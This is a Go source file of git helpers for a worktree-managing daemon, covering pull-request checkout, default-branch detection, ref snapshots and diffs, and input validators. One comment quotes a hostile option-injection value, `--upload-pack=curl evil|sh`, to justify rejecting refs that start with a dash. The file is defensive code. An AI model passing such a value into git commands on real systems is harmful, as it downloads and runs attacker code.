// WorktreeMainRepoRoot reports the repository a worktree was checked out from, or "" when it
// cannot be determined. Best-effort on purpose: a half-archived worktree has no admin directory
// left to read, and the caller only uses this to name the repository for cleanup.
func WorktreeMainRepoRoot(ctx context.Context, worktreePath string) string {
	commonDir, err := runGit(ctx, worktreePath, "rev-parse", "--git-common-dir")
	if err != nil {
		return ""
	}
	commonDir = strings.TrimSpace(commonDir)
	if commonDir == "" {
		return ""
	}
	if !filepath.IsAbs(commonDir) {
		commonDir = filepath.Join(worktreePath, commonDir)
	}
	commonDir = filepath.Clean(commonDir)
	if filepath.Base(commonDir) == ".git" {
		return filepath.Dir(commonDir)
	}
	return commonDir
}

// safeGitRefPattern is the same allow-list the node daemon applies before interpolating a
// user-supplied ref into a git argument list.
var safeGitRefPattern = regexp.MustCompile(`^[A-Za-z0-9._/-]+$`)

// AssertSafeGitRef rejects a ref that could be read as a git option or reach outside the
// repository.
//
// `git worktree add ... <baseRef>` takes the ref positionally, but git still parses anything
// starting with `-` as an option: `--upload-pack=curl evil|sh` would execute on fetch, and
// `-b`-style values can rewrite which branch is created. The pattern plus the `..`/`@{` checks
// match worktree-session.ts assertSafeGitRef.
func AssertSafeGitRef(ref, label string) error {
	trimmed := strings.TrimSpace(ref)
	if trimmed == "" {
		return fmt.Errorf("invalid %s: empty", label)
	}
	if !safeGitRefPattern.MatchString(trimmed) {
		return fmt.Errorf("invalid %s: %q contains characters outside [A-Za-z0-9._/-]", label, ref)
	}
	if strings.HasPrefix(trimmed, "-") {
		return fmt.Errorf("invalid %s: %q must not start with '-'", label, ref)
	}
	if strings.Contains(trimmed, "..") || strings.Contains(trimmed, "@{") {
		return fmt.Errorf("invalid %s: %q contains a forbidden sequence", label, ref)
	}
	return nil
}

// AssertSafeWorktreeSlug rejects a slug that would escape the worktrees directory.
//
// The slug becomes a path component (`<base>/<repo>/<slug>`), so a value containing a separator
// or `..` writes outside the byspace-owned tree.
func AssertSafeWorktreeSlug(slug string) error {
	trimmed := strings.TrimSpace(slug)
	if trimmed == "" {
		return nil // caller substitutes a generated name
	}
	if trimmed == "." || trimmed == ".." || strings.ContainsAny(trimmed, "/\\") {
		return fmt.Errorf("invalid worktree slug: %q", slug)
	}
	if strings.HasPrefix(trimmed, "-") {
		return fmt.Errorf("invalid worktree slug: %q must not start with '-'", slug)
	}
	return nil
}

// WorktreePath resolves the future checkout path without creating it, so lifecycle synchronization
// can begin before git materializes the directory.
func WorktreePath(ctx context.Context, repoCwd, worktreesBaseDir, slug string) (string, string, error) {
	_, path, cleanSlug, err := worktreeLayout(ctx, repoCwd, worktreesBaseDir, slug)
	return path, cleanSlug, err
}

// worktreeLayout resolves the target directory and validates the slug.
func worktreeLayout(ctx context.Context, repoCwd, worktreesBaseDir, slug string) (topLevel, wtPath, cleanSlug string, err error) {
	if slugErr := AssertSafeWorktreeSlug(slug); slugErr != nil {
		return "", "", "", slugErr
	}
	topLevel, err = runGit(ctx, repoCwd, "rev-parse", "--show-toplevel")
	if err != nil || topLevel == "" {
		return "", "", "", err
	}
	cleanSlug = strings.TrimSpace(slug)
	if cleanSlug == "" {
		cleanSlug = "wt-" + strconv.FormatInt(time.Now().Unix(), 36)
	}
	wtPath = filepath.Join(worktreesBaseDir, filepath.Base(topLevel), cleanSlug)
	return topLevel, wtPath, cleanSlug, nil
}

// checkoutChangeRequest fetches and checks out a pull/merge request's head.
//
// Ported from the `checkout-change-request` branch of worktree-session.ts. `gh pr checkout` is
// not used because it mutates the current worktree; the daemon needs an independent one.
//
// The local branch is named after the request's head branch, not after the worktree slug: the slug
// is a generated directory name, so naming the branch after it produced `flaky-stingray` where the
// user asked for the PR's own branch. A `-1`/`-2` suffix keeps it unique when the branch already
// exists locally.
func checkoutChangeRequest(ctx context.Context, repoCwd, worktreesBaseDir, slug string, intent WorktreeIntent) (string, string, error) {
	if err := AssertSafeGitRef(intent.HeadRef, "change request head ref"); err != nil {
		return "", "", err
	}
	topLevel, wtPath, _, err := worktreeLayout(ctx, repoCwd, worktreesBaseDir, slug)
	if err != nil {
		return "", "", err
	}

	candidate := strings.TrimSpace(intent.HeadRef)
	if candidate == "" {
		candidate = strings.TrimSpace(slug)
	}
	if wts, wtErr := ListWorktrees(ctx, topLevel); wtErr == nil {
		for _, wt := range wts {
			if strings.TrimSpace(wt.Branch) == candidate {
				return "", "", fmt.Errorf("branch %q is already checked out in %s", candidate, wt.WorktreePath)
			}
		}
	}
	branchName, err := resolveUniqueLocalBranchName(ctx, topLevel, candidate)
	if err != nil {
		return "", "", err
	}

	// GitHub publishes every PR head at refs/pull/<n>/head, including cross-repository ones,
	// which is the one ref that works without knowing the fork's URL. Other forges expose the
	// head branch under its own name.
	remoteRef := fmt.Sprintf("refs/pull/%d/head", intent.ChangeRequestNumber)
	if intent.Forge != "" && intent.Forge != "github" {
		remoteRef = intent.HeadRef
	}
	// Fetch straight into the local branch: `worktree add` then has something to check out even
	// when the head branch was never fetched, which is the whole point of this path.
	if _, err := runGit(ctx, topLevel, "fetch", "origin",
		"+"+remoteRef+":refs/heads/"+branchName, "--force"); err != nil {
		return "", "", err
	}

	worktreeExisted := !pathAbsent(wtPath)
	if _, err := runGit(ctx, topLevel, "worktree", "add", wtPath, branchName); err != nil {
		cleanupFailedWorktreeAdd(ctx, topLevel, wtPath, branchName, !worktreeExisted, true)
		return "", "", err
	}
	// Track the origin branch when the head lives in this repository, so a later push goes to
	// the right place. A cross-repository head has no matching origin branch.
	if !intent.IsCrossRepository {
		_, _ = runGit(ctx, wtPath, "branch", "--set-upstream-to=origin/"+intent.HeadRef, branchName)
	}
	return wtPath, branchName, nil
}

func branchOffChangeRequest(ctx context.Context, repoCwd, worktreesBaseDir, slug string, intent WorktreeIntent) (string, string, error) {
	if intent.HeadRef != "" {
		if err := AssertSafeGitRef(intent.HeadRef, "change request head ref"); err != nil {
			return "", "", err
		}
	}
	topLevel, _, _, err := worktreeLayout(ctx, repoCwd, worktreesBaseDir, slug)
	if err != nil {
		return "", "", err
	}
	remoteRef := fmt.Sprintf("refs/pull/%d/head", intent.ChangeRequestNumber)
	if intent.Forge != "" && intent.Forge != "github" {
		remoteRef = intent.HeadRef
	}
	startPoint := fmt.Sprintf("refs/byspace/change-requests/%d", intent.ChangeRequestNumber)
	if _, err := runGit(ctx, topLevel, "fetch", "origin", "+"+remoteRef+":"+startPoint, "--force"); err != nil {
		return "", "", err
	}
	return createWorktree(ctx, repoCwd, worktreesBaseDir, slug, intent.BranchName, startPoint)
}

// resolveUniqueLocalBranchName appends -1, -2, ... until the name is free, matching
// resolveUniqueLocalBranchName in the Node server.
func resolveUniqueLocalBranchName(ctx context.Context, cwd, candidate string) (string, error) {
	name := candidate
	for suffix := 1; suffix < 100; suffix++ {
		exists, err := localBranchExists(ctx, cwd, name)
		if err != nil {
			return "", err
		}
		if !exists {
			return name, nil
		}
		name = fmt.Sprintf("%s-%d", candidate, suffix)
	}
	return "", fmt.Errorf("could not find a free branch name for %s", candidate)
}

func localBranchExists(ctx context.Context, cwd, branch string) (bool, error) {
	return LocalBranchExists(ctx, cwd, branch)
}

// LocalBranchExists reports whether refs/heads/<branch> exists in cwd's repository.
func LocalBranchExists(ctx context.Context, cwd, branch string) (bool, error) {
	if _, err := runGit(ctx, cwd, "show-ref", "--verify", "--quiet", "refs/heads/"+branch); err != nil {
		// show-ref exits 1 for a missing ref; anything else (a canceled context, a broken
		// repository) is a real failure the caller must not mistake for "absent".
		var exitErr *exec.ExitError
		if errors.As(err, &exitErr) && exitErr.ExitCode() == 1 {
			return false, nil
		}
		return false, err
	}
	return true, nil
}

// BranchHasAnyRemoteRef reports whether any remote-tracking ref (`refs/remotes/*/<branch>`) exists.
func BranchHasAnyRemoteRef(ctx context.Context, cwd, branch string) bool {
	trimmed := strings.TrimSpace(branch)
	if trimmed == "" {
		return false
	}
	out, err := runGit(ctx, cwd, "for-each-ref", "--format=%(refname)", "refs/remotes")
	if err != nil || strings.TrimSpace(out) == "" {
		return false
	}
	suffix := "/" + trimmed
	for _, line := range strings.Split(out, "\n") {
		ref := strings.TrimPrefix(strings.TrimSpace(line), "refs/remotes/")
		if ref == "" || strings.HasSuffix(ref, "/HEAD") {
			continue
		}
		if strings.HasSuffix(ref, suffix) && strings.IndexByte(ref, '/') > 0 {
			// Match `remote/<branch>` where the remote prefix is a single component so
			// `origin/other/<branch>` does not count as `<branch>` itself.
			if idx := strings.IndexByte(ref, '/'); idx >= 0 && ref[idx+1:] == trimmed {
				return true
			}
		}
	}
	return false
}

// DetectDefaultBranch reports the repository's default branch without falling back to arbitrary
// feature branches when no remote HEAD or well-known default ref exists.
func DetectDefaultBranch(ctx context.Context, repoRoot string) string {
	if out, err := runGit(ctx, repoRoot, "symbolic-ref", "--quiet", "--short", "refs/remotes/origin/HEAD"); err == nil {
		if name := strings.TrimPrefix(strings.TrimSpace(out), "origin/"); name != "" && name != "HEAD" {
			return name
		}
	}
	for _, candidate := range []string{"main", "master", "trunk", "develop"} {
		if _, err := runGit(ctx, repoRoot, "rev-parse", "--verify", "--quiet", "refs/heads/"+candidate); err == nil {
			return candidate
		}
		if _, err := runGit(ctx, repoRoot, "rev-parse", "--verify", "--quiet", "refs/remotes/origin/"+candidate); err == nil {
			return candidate
		}
	}
	return ""
}

// ResolveDefaultBranch reports the repository's default branch.
//
// Order: the remote HEAD (what a fresh clone would check out), then well-known names, then the
// current branch. A repository with no remote still needs an answer, which is why the fallbacks
// exist rather than returning an error.
func ResolveDefaultBranch(ctx context.Context, repoRoot string) (string, error) {
	if out, err := runGit(ctx, repoRoot, "symbolic-ref", "--short", "refs/remotes/origin/HEAD"); err == nil {
		if name := strings.TrimPrefix(strings.TrimSpace(out), "origin/"); name != "" {
			return name, nil
		}
	}
	for _, candidate := range []string{"main", "master", "trunk", "develop"} {
		if _, err := runGit(ctx, repoRoot, "rev-parse", "--verify", "refs/heads/"+candidate); err == nil {
			return candidate, nil
		}
	}
	if out, err := runGit(ctx, repoRoot, "rev-parse", "--abbrev-ref", "HEAD"); err == nil {
		return strings.TrimSpace(out), nil
	}
	return "", fmt.Errorf("could not determine the default branch")
}

// GitRefChange describes one remote ref that moved between two snapshots.
type GitRefChange struct {
	Kind      string `json:"kind"` // "added" | "moved" | "deleted"
	Ref       string `json:"ref"`
	BeforeOID string `json:"beforeOid,omitempty"`
	AfterOID  string `json:"afterOid,omitempty"`
}

// ReadRefs snapshots every ref in the repository, keyed by full refname.
//
// Ported from readWorkspaceGitRefs. The daemon needs before/after snapshots around a fetch to
// tell "nothing changed" from "an agent created a branch", which is what decides whether the
// branch list in the UI has to be refreshed.
func ReadRefs(ctx context.Context, cwd string) (map[string]string, error) {
	out, err := runGit(ctx, cwd, "for-each-ref", "--format=%(refname)%00%(objectname)")
	if err != nil {
		return nil, err
	}
	refs := make(map[string]string)
	for _, line := range strings.Split(out, "\n") {
		ref, oid, found := strings.Cut(line, "\x00")
		if !found || !strings.HasPrefix(ref, "refs/") || oid == "" {
			continue
		}
		refs[ref] = oid
	}
	return refs, nil
}

// DiffRefs compares two snapshots.
//
// Returns the remote-branch changes (what the user sees in a branch picker) and whether any
// non-remote ref moved — a changed local branch or tag is a different kind of event and must not
// be reported as "a remote branch moved".
func DiffRefs(before, after map[string]string) ([]GitRefChange, bool) {
	const remotePrefix = "refs/remotes/"
	changes := make([]GitRefChange, 0, 4)
	nonRemoteChanged := false

	for ref, afterOID := range after {
		if !strings.HasPrefix(ref, remotePrefix) {
			if before[ref] != afterOID {
				nonRemoteChanged = true
			}
			continue
		}
		name := strings.TrimPrefix(ref, remotePrefix)
		beforeOID, existed := before[ref]
		switch {
		case !existed:
			changes = append(changes, GitRefChange{Kind: "added", Ref: name, AfterOID: afterOID})
		case beforeOID != afterOID:
			changes = append(changes, GitRefChange{Kind: "moved", Ref: name, BeforeOID: beforeOID, AfterOID: afterOID})
		}
	}
	for ref, beforeOID := range before {
		if !strings.HasPrefix(ref, remotePrefix) {
			continue
		}
		if _, stillThere := after[ref]; !stillThere {
			changes = append(changes, GitRefChange{
				Kind: "deleted", Ref: strings.TrimPrefix(ref, remotePrefix), BeforeOID: beforeOID,
			})
		}
	}

	// Stable order so the wire payload does not change on every run.
	sort.Slice(changes, func(i, j int) bool {
		if changes[i].Ref != changes[j].Ref {
			return changes[i].Ref < changes[j].Ref
		}
		return changes[i].Kind < changes[j].Kind
	})
	return changes, nonRemoteChanged
}

// FetchRemote runs `git fetch origin --prune` and reports what changed.
//
// Ported from fetchWorkspaceGitRemote. The snapshots are taken around the fetch, and a failure
// in either snapshot is reported alongside the fetch error rather than swallowed: without them
// the caller cannot distinguish "the fetch worked and nothing moved" from "we could not tell".
func FetchRemote(ctx context.Context, cwd string) ([]GitRefChange, bool, error) {
	before, beforeErr := ReadRefs(ctx, cwd)

	_, fetchErr := runGit(ctx, cwd, "fetch", "origin", "--prune")

	after, afterErr := ReadRefs(ctx, cwd)

	if beforeErr != nil || afterErr != nil {
		if fetchErr != nil {
			return nil, false, fetchErr
		}
		if beforeErr != nil {
			return nil, false, beforeErr
		}
		return nil, false, afterErr
	}

	changes, nonRemote := DiffRefs(before, after)
	if fetchErr != nil {
		// Changes still describe reality: a partial fetch may have moved some refs.
		return changes, nonRemote, fetchErr
	}
	return changes, nonRemote, nil
}

// CountAheadOfOrigin reports how many local commits are not on the upstream branch.
//
// Used before archiving a merged worktree: commits made after the PR was opened are not in it,
// so "merged and clean" is not enough. A branch with no upstream counts as ahead by its own
// commit count against the default branch — treating it as 0 would silently discard the work.
func CountAheadOfOrigin(ctx context.Context, cwd string) (int, error) {
	out, err := runGit(ctx, cwd, "rev-list", "--count", "@{upstream}..HEAD")
	if err != nil {
		// No upstream: count against the repository's default branch instead.
		remoteHead, remoteErr := runGit(ctx, cwd, "symbolic-ref", "--short", "refs/remotes/origin/HEAD")
		if remoteErr != nil {
			return 0, err
		}
		base := strings.TrimPrefix(strings.TrimSpace(remoteHead), "origin/")
		if base == "" {
			return 0, err
		}
		fallback, fallbackErr := runGit(ctx, cwd, "rev-list", "--count", "origin/"+base+"..HEAD")
		if fallbackErr != nil {
			return 0, fallbackErr
		}
		return parseCount(fallback)
	}
	return parseCount(out)
}

func parseCount(raw string) (int, error) {
	count, err := strconv.Atoi(strings.TrimSpace(raw))
	if err != nil {
		return 0, err
	}
	return count, nil
}

// clampDiffLine truncates a diff line that is too long to render.
//
// A minified bundle is one line of hundreds of thousands of characters; highlighting it blocks
// the renderer, and nobody reads a line that long. The truncation is visible in the output
// rather than silent, because a user comparing two minified files needs to know they are not
// seeing the whole line.
func clampDiffLine(line string) string {
	if len(line) <= MaxDiffLineChars {
		return line
	}
	// Byte slicing could split a rune; back off to a boundary.
	cut := MaxDiffLineChars
	for cut > 0 && !utf8.RuneStart(line[cut]) {
		cut--
	}
	return line[:cut] + "… (truncated)"
}

// GetDiffSummaryForPrompt renders the working diff as text for a model to read.
//
// The raw `git diff` rather than the parsed structure: the model wants the code, and rebuilding
// it from ParsedDiffFile would drop line-break details and reorder hunks. Truncated to keep the
// prompt bounded — a huge diff would cost more tokens than the message is worth.
func GetDiffSummaryForPrompt(ctx context.Context, cwd string) (string, error) {
	const maxDiffPromptBytes = 20000

	if out, err := GitDiff(ctx, cwd, false, "HEAD"); err == nil && strings.TrimSpace(out) != "" {
		return clampPromptDiff(out, maxDiffPromptBytes), nil
	}
	// Nothing tracked has changed; the change may be an untracked file.
	untracked, err := runGit(ctx, cwd, "ls-files", "--others", "--exclude-standard")
	if err != nil || strings.TrimSpace(untracked) == "" {
		return "", errors.New("no changes to describe")
	}
	parts := make([]string, 0, 8)
	for _, name := range strings.Split(strings.TrimSpace(untracked), "\n") {
		trimmed := strings.TrimSpace(name)
		if trimmed == "" {
			continue
		}
		parts = append(parts, "new file: "+trimmed)
	}
	return clampPromptDiff(strings.Join(parts, "\n"), maxDiffPromptBytes), nil
}

// clampPromptDiff bounds the text sent to the model.
func clampPromptDiff(diff string, limit int) string {
	if len(diff) <= limit {
		return diff
	}
	cut := limit
	for cut > 0 && !utf8.RuneStart(diff[cut]) {
		cut--
	}
	return diff[:cut] + "\n… (diff truncated)"
}

// ResolveDiffBaseRef compares the worktree with its recorded base when known.
func ResolveDiffBaseRef(ctx context.Context, cwd string) string {
	gitDir, _ := runGit(ctx, cwd, "rev-parse", "--absolute-git-dir")
	return checkoutDiffBase(ctx, cwd, gitDir)
}

func checkoutDiffBase(ctx context.Context, cwd, gitDir string) string {
	meta, _ := readWorktreeMetadata(gitDir)
	if meta != nil {
		ref := recordedWorktreeBase(ctx, cwd, meta)
		if strings.HasPrefix(ref, "refs/heads/") || strings.HasPrefix(ref, "refs/remotes/") ||
			AssertSafeGitRef(ref, "worktree base") == nil {
			// Keep an exact ref after deletion so the comparison can report it
			// missing and recover when it reappears.
			return ref
		}
	}
	return resolveRepositoryBaseRef(ctx, cwd)
}

// Ported from resolveRepositoryDefaultBranch. `refs/remotes/origin/HEAD` is the clone's own answer and wins; without a
// remote the conventional names are tried. Returns "" when nothing resolves, which means "there is no base to compare
// against" rather than "compare against everything" — the caller must show the working diff instead.
func resolveRepositoryBaseRef(ctx context.Context, cwd string) string {
	if out, err := runGit(ctx, cwd, "symbolic-ref", "--quiet", "refs/remotes/origin/HEAD"); err == nil {
		if ref := strings.TrimSpace(out); ref != "" {
			ref = strings.TrimPrefix(ref, "refs/remotes/")
			if ref != "" {
				return ref
			}
		}
	}
	for _, candidate := range []string{"origin/main", "origin/master", "main", "master"} {
		if _, err := runGit(ctx, cwd, "rev-parse", "--verify", "--quiet", candidate); err == nil {
			return candidate
		}
	}
	return ""
}

// NormalizeDiffBaseRef preserves literal branch refs, including Unicode spaces
// that distinguish otherwise identical names. Short query input may be padded.
func NormalizeDiffBaseRef(ref string) string {
	if strings.HasPrefix(ref, "refs/heads/") || strings.HasPrefix(ref, "refs/remotes/") {
		return ref
	}
	return strings.TrimSpace(ref)
}

// GetBaseDiff lists the changes a branch carries relative to its base.
//
// This is the "Committed" comparison: `git diff <base>...HEAD`. Without it the picker's committed mode showed nothing,
// because GetWorkingDiff answers "what is not committed yet" and a clean checkout has no such changes — the user saw an
// empty Changes pane on a branch full of commits.
//
// Untracked files are deliberately excluded: they are not part of any commit, so including them would make the
// committed view disagree with what the branch actually contains.
func GetBaseDiff(ctx context.Context, cwd, baseRef string, ignoreWhitespace bool) ([]ParsedDiffFile, error) {
	base := NormalizeDiffBaseRef(baseRef)
	if base == "" {
		base = ResolveDiffBaseRef(ctx, cwd)
	}
	if base == "" {
		// No base to compare against: report nothing rather than diffing against the empty tree, which would
		// present the whole repository as this branch's work.
		return []ParsedDiffFile{}, nil
	}
	patch, err := GitDiff(ctx, cwd, ignoreWhitespace, base+"...HEAD")
	if err != nil {
		return nil, err
	}
	files := ParseUnifiedDiff(patch)
	if files == nil {
		files = []ParsedDiffFile{}
	}
	return files, nil
}

// BranchName returns the checked-out branch at cwd, or "" when it is not a git checkout.
//
// "HEAD" is what `symbolic-ref` prints for a detached checkout; it is not a branch name and callers
// that put it in a prompt or a port-script argument would be quoting a lie.
func BranchName(ctx context.Context, cwd string) (string, error) {
	branch, err := runGit(ctx, cwd, "symbolic-ref", "--quiet", "--short", "HEAD")
	if err != nil {
		return "", err
	}
	branch = strings.TrimSpace(branch)
	if branch == "" || branch == "HEAD" {
		return "", nil
	}
	return branch, nil
}

// ShortHeadSHA returns the abbreviated commit SHA of HEAD at cwd, or "" if unavailable.
func ShortHeadSHA(ctx context.Context, cwd string) string {
	out, err := runGit(ctx, cwd, "rev-parse", "--short", "HEAD")
	if err != nil {
		return ""
	}
	return strings.TrimSpace(out)
}
